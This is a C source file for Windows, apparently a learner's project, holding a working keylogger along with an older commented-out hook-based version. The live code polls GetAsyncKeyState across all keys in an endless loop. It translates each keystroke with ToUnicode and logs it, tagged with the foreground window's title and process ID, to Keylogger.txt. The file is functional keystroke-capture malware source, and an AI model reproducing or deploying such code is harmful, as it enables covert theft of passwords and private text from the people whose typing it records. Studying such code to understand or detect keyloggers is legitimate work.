#include <Windows.h>
#include <stdio.h>
#include <string.h>

// This is part of the old implementation
#define WM_KEYDOWN      0x0100
#define WM_KEYUP        0x0101
#define MONITOR_TIME    10000

// This is part of the new implementation
#define KEY_STATE_PRESSED 0x01
#define KEYLOG_BUFFER_LEN 250
#define KEYLOG_FILE_PATH  L"Keylogger.txt"

HHOOK g_hKeyboardHook = NULL;
HANDLE g_FileHandle = NULL;

/*
LRESULT CALLBACK WindowProc(HWND hwnd, UINT uMsg, WPARAM wParam, LPARAM lParam)
{
    wchar_t msg[32];
    switch (uMsg)
    {
    case WM_SYSKEYDOWN:
        printf(msg, L"WM_SYSKEYDOWN: 0x%x\n", wParam);
        OutputDebugString(msg);
        break;

    case WM_SYSCHAR:
        printf(msg, L"WM_SYSCHAR: %c\n", (wchar_t)wParam);
        OutputDebugString(msg);
        break;

    case WM_SYSKEYUP:
        printf(msg, L"WM_SYSKEYUP: 0x%x\n", wParam);
        OutputDebugString(msg);
        break;

    case WM_KEYDOWN:
        printf(msg, L"WM_KEYDOWN: 0x%x\n", wParam);
        OutputDebugString(msg);
        break;

    case WM_KEYUP:
        printf(msg, L"WM_KEYUP: 0x%x\n", wParam);
        OutputDebugString(msg);
        break;

    case WM_CHAR:
        printf(msg, L"WM_CHAR: %c\n", (wchar_t)wParam);
        OutputDebugString(msg);
        break;

    }
    return DefWindowProc(m_hwnd, uMsg, wParam, lParam);
}


LRESULT HookCallback(int nCode, WPARAM wParam, LPARAM lParam) {
    if (wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT *pKeyboardParam = (KBDLLHOOKSTRUCT*)lParam;
        if (pKeyboardParam->vkCode == VK_UP) {
            printf("[ # ] UP ARROW key pressed \n");
        }
    }

    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

// void KeyboardLogger(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam) {
BOOL KeyboardLogger() {
    MSG Msg = { 0 };

    g_hKeyboardHook = SetWindowsHookExW(
        WH_KEYBOARD_LL,
        (HOOKPROC)HookCallback,
        NULL,
        NULL
    );

    if (!g_hKeyboardHook) {
        printf("[!] SetWindowsHookExW Failed With Error: %d \n", GetLastError());
        return FALSE;
    }

    while (GetMessageW(&Msg, NULL, NULL, NULL)) {
        TranslateMessage(&Msg);
        DispatchMessage(&Msg);
    }

    return TRUE;
}

int main(void) {

    HANDLE hThread      = NULL;
    DWORD dwThreadId    = NULL;

     hThread = CreateThread(NULL, NULL, (LPTHREAD_START_ROUTINE)KeyboardLogger, NULL, NULL, &dwThreadId);
    
    if (hThread) {
        printf("Capturing key strokes on the following thread: %d\n", dwThreadId);
        WaitForSingleObject(hThread, MONITOR_TIME);
    }
    
    What I think I need to do to create a keylogger.

    1. We obviously need to to have while loop to continuously look out for keystrokes.
    2. How do we 'hook' into the keyboard?
    // MSG is a structure that contains info from a thread's message queue.
    //MSG msg;
    while ( GetMessage(&msg, NULL, 0, 0) ) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    return 0;
}*/


// Just learned we could do the keylogging in a much easier way by checking
// the least significant bit from the GetAsyncKeyState() function. That's pretty
// cool.

WCHAR g_TitleBuffer[KEYLOG_BUFFER_LEN + 1] = { 0 };


// Capture the current application and process ID to know where the logged keys
// come from.
VOID ProcessWindowTitle() {
    WCHAR Buffer[KEYLOG_BUFFER_LEN + 1] = { 0 };
    WCHAR Title[KEYLOG_BUFFER_LEN + 1]  = { 0 };
    DWORD ProcessId                     = { 0 };
    HWND  CurrentWindow                 = { 0 };
    DWORD BytesWritten                  = { 0 };

    // This function securely fills a block of memory with zeros in a way that
    // is guaranteed not to be optimized away by the compiler.
    RtlSecureZeroMemory(Buffer, sizeof(Buffer));
    RtlSecureZeroMemory(Title, sizeof(Title));

    // Get the current foreground/active window title
    // and log it into the file if it changed
    if (( CurrentWindow = GetForegroundWindow() )) {
        GetWindowThreadProcessId(CurrentWindow, &ProcessId);
        // Get the Window title name and associated process ID
        if (!GetWindowTextW(CurrentWindow, Buffer, sizeof(Buffer))) {
            swprintf(Buffer, KEYLOG_BUFFER_LEN, L"(No Title)");
        }

        // Check whenever the title has changed.
        // If yes then log the current window to the file
        if (wcsncmp(g_TitleBuffer, Buffer, wcslen(Buffer)) != 0) {
            memcpy(g_TitleBuffer, Buffer, sizeof(Buffer));

            swprintf(Title, sizeof(Title), L"\n\n[%ld] %ls\n", ProcessId, g_TitleBuffer);

            if (!WriteFile(g_FileHandle, Title, wcslen(Title) * sizeof(wchar_t), &BytesWritten, NULL)) {
                printf("[-] WriteFile Failed w/ Error: %lu\n", GetLastError());
                return;
            }
        }
    }
}

VOID ProcessKey(UINT Key) {
    BYTE  Keyboard[256]                      = { 0 };
    WCHAR Unicode[2]                        = { 0 };
    WCHAR Buffer[KEYLOG_BUFFER_LEN + 1]     = { 0 };
    DWORD BytesWritten                      = { 0 };

    RtlSecureZeroMemory(Keyboard, sizeof(Keyboard));
    RtlSecureZeroMemory(Unicode, sizeof(Unicode));
    RtlSecureZeroMemory(Buffer, sizeof(Buffer));
    
    // Log the current window
    ProcessWindowTitle();

    // Before calling GetKeyboardState we are going to
    // GetKeyState to properly get the keyboard state.
    GetKeyState(0);
    GetKeyboardState(Keyboard);

    switch (Key) {
        case VK_CONTROL:
            // This is just CTRL, not worth logging.
            break;
        case VK_ESCAPE:
            swprintf(Buffer, KEYLOG_BUFFER_LEN, L"[ESCAPE]");
            break;
        case VK_RETURN:
            swprintf(Buffer, KEYLOG_BUFFER_LEN, L"[RETURN]");
            break;
        case VK_BACK:
            swprintf(Buffer, KEYLOG_BUFFER_LEN, L"[BACK]");
            break;
        case VK_TAB:
            swprintf(Buffer, KEYLOG_BUFFER_LEN, L"[TAB]");
            break;
        case VK_SPACE:
            swprintf(Buffer, KEYLOG_BUFFER_LEN, L"[SPACE]");
            break;
        default:
            if (ToUnicode(Key, MapVirtualKey(Key, MAPVK_VK_TO_VSC), Keyboard, Unicode, 1, 0) > 0) {
                swprintf(Buffer, KEYLOG_BUFFER_LEN, L"%ls", Unicode);
            }
    }

    // Write the logged keystroke to the file
    if (!WriteFile(g_FileHandle, Buffer, wcslen(Buffer) * sizeof(WCHAR), &BytesWritten, NULL)) {
        printf("[-] WriteFile Failed w/ Error %lu\n", GetLastError());
        return;
    }
}

VOID Keylogger(VOID) {
    g_FileHandle = CreateFileW(KEYLOG_FILE_PATH, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_FileHandle == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW Failed w/ Error: %lu\n", GetLastError());
        return;
    }

    puts("[*] Started Keylogger!");

    do {
        for (INT Key = 8; Key < 256; Key++) {
            if (GetAsyncKeyState(Key) & KEY_STATE_PRESSED) {
                /* printf("Key pressed:\n"
                    " - Virtual Key: 0x%x\n"
                    " - Scan Code  : 0x%x\n",
                    Key, MapVirtualKeyW(Key, MAPVK_VK_TO_VSC)); */
                ProcessKey(Key);
            }
        }
        Sleep(50);
    } while (TRUE);
}

int main() {

    Keylogger();

    return 0;
}